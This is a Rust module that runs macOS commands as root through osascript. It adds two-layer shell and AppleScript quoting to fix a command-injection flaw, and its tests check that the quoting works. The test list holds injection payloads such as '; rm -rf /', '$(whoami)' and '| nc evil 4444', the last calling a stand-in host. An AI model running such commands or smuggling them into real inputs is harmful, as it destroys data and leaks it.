//! Native macOS authorization for privileged commands.
//!
//! Wraps `osascript` to run shell commands as root via AppleScript's
//! `do shell script ... with administrator privileges`. The user is
//! prompted by securityd to authenticate.
//!
//! ## Security model
//!
//! The previous public API (`execute_script_with_privileges(script: &str)`)
//! took an arbitrary string and only escaped it for AppleScript's *string
//! literal* — but `do shell script` then passes that string through
//! `/bin/sh -c`, where shell metacharacters like `;`, `|`, `$()`, backticks,
//! `\n` retain their meaning. A future caller passing user-controlled data
//! would have allowed arbitrary command injection running as root.
//!
//! The new API takes a program path and a slice of args, builds a properly
//! shell-quoted command line, and only then wraps it in AppleScript. Each
//! arg is single-quoted with embedded single quotes escaped using the
//! standard `'\''` pattern, then the resulting shell command is escaped
//! for AppleScript's string literal syntax. Two layers of escaping, each
//! handled at its own layer.
//!
//! Callers should never pass user input as the `program` path. Args may
//! contain arbitrary bytes — they're quoted into a single shell argv slot.

use std::path::Path;
use std::process::Command;

/// Execute `program` with `args` as root via AppleScript's
/// `do shell script ... with administrator privileges`.
///
/// Returns `Ok(true)` on success, `Ok(false)` if the user cancelled the
/// authentication prompt, `Err` on any other failure.
pub fn execute_with_privileges(program: &Path, args: &[&str]) -> Result<bool, String> {
    let program_str = program
        .to_str()
        .ok_or_else(|| "program path is not valid UTF-8".to_string())?;

    // Layer 1: build a shell command line where each token is single-quoted.
    // Single-quoting in POSIX sh disables every form of expansion EXCEPT
    // single quotes themselves, which we encode as '\'' (close, escaped
    // single quote, reopen). After this step, the shell can't be tricked
    // into interpreting metacharacters from the args.
    let mut sh_command = shell_single_quote(program_str);
    for arg in args {
        sh_command.push(' ');
        sh_command.push_str(&shell_single_quote(arg));
    }

    // Layer 2: AppleScript string-literal escaping. AppleScript uses C-style
    // backslash escapes inside double-quoted strings. We escape backslashes
    // and double quotes; tabs/newlines are accepted literally inside the
    // string (and would already have been single-quoted by layer 1 anyway).
    let applescript_arg = sh_command.replace('\\', "\\\\").replace('"', "\\\"");
    let applescript = format!(
        "do shell script \"{}\" with administrator privileges",
        applescript_arg
    );

    let output = Command::new("osascript")
        .args(["-e", &applescript])
        .output()
        .map_err(|e| format!("Failed to run osascript: {}", e))?;

    if output.status.success() {
        Ok(true)
    } else {
        let stderr = String::from_utf8_lossy(&output.stderr);
        // User cancelled the authentication dialog.
        if stderr.contains("-128") || stderr.contains("User canceled") {
            return Ok(false);
        }
        Err(stderr.trim().to_string())
    }
}

/// Wrap `s` in POSIX shell single quotes, escaping any embedded single
/// quotes via the canonical `'\''` pattern.
///
/// Result is safe to embed as a single argv token in a `/bin/sh -c` string —
/// the shell will not perform expansion, word-splitting, or interpretation
/// of metacharacters on the contents.
pub(crate) fn shell_single_quote(s: &str) -> String {
    let mut out = String::with_capacity(s.len() + 2);
    out.push('\'');
    for c in s.chars() {
        if c == '\'' {
            // Close the current single-quoted string, emit an escaped
            // single quote, then reopen.
            out.push_str("'\\''");
        } else {
            out.push(c);
        }
    }
    out.push('\'');
    out
}

#[cfg(test)]
mod tests {
    use super::shell_single_quote;

    #[test]
    fn quotes_simple_string() {
        assert_eq!(shell_single_quote("hello"), "'hello'");
    }

    #[test]
    fn quotes_empty_string() {
        assert_eq!(shell_single_quote(""), "''");
    }

    #[test]
    fn escapes_embedded_single_quote() {
        // The canonical bourne-shell trick: close the quoted string,
        // emit an escaped single quote, reopen.
        assert_eq!(shell_single_quote("it's"), r#"'it'\''s'"#);
    }

    #[test]
    fn neutralizes_shell_metacharacters() {
        // Each of these would be a command-injection vector if interpreted
        // by the shell. After single-quoting, all are inert.
        for payload in [
            "; rm -rf /",
            "$(whoami)",
            "`id`",
            "&& echo pwned",
            "| nc evil 4444",
            "\nrm -rf /",
            "<&0",
            ">/etc/passwd",
            "*",
            "~/secrets",
            "${HOME}",
        ] {
            let quoted = shell_single_quote(payload);
            assert!(
                quoted.starts_with('\'') && quoted.ends_with('\''),
                "must be wrapped in single quotes: {} -> {}",
                payload,
                quoted
            );
            // The dangerous bytes are still present (we don't strip
            // them) but they're inside single quotes, so the shell
            // treats them as literal text.
            //
            // The only character that needs special handling is `'`
            // itself — and `payload` here doesn't contain any.
            let interior = &quoted[1..quoted.len() - 1];
            assert_eq!(interior, payload, "interior must equal payload");
        }
    }

    #[test]
    fn handles_nested_single_quotes() {
        // Multiple embedded single quotes — make sure each is escaped.
        let result = shell_single_quote("a'b'c");
        assert_eq!(result, r#"'a'\''b'\''c'"#);
    }

    #[test]
    fn handles_backslashes_literally() {
        // Inside single quotes, backslash is NOT special — we don't need
        // to escape it for the shell. The AppleScript layer above us
        // handles its own backslash escaping.
        assert_eq!(shell_single_quote("a\\b"), "'a\\b'");
    }

    #[test]
    fn handles_unicode() {
        assert_eq!(shell_single_quote("café"), "'café'");
        assert_eq!(shell_single_quote("日本語"), "'日本語'");
    }
}
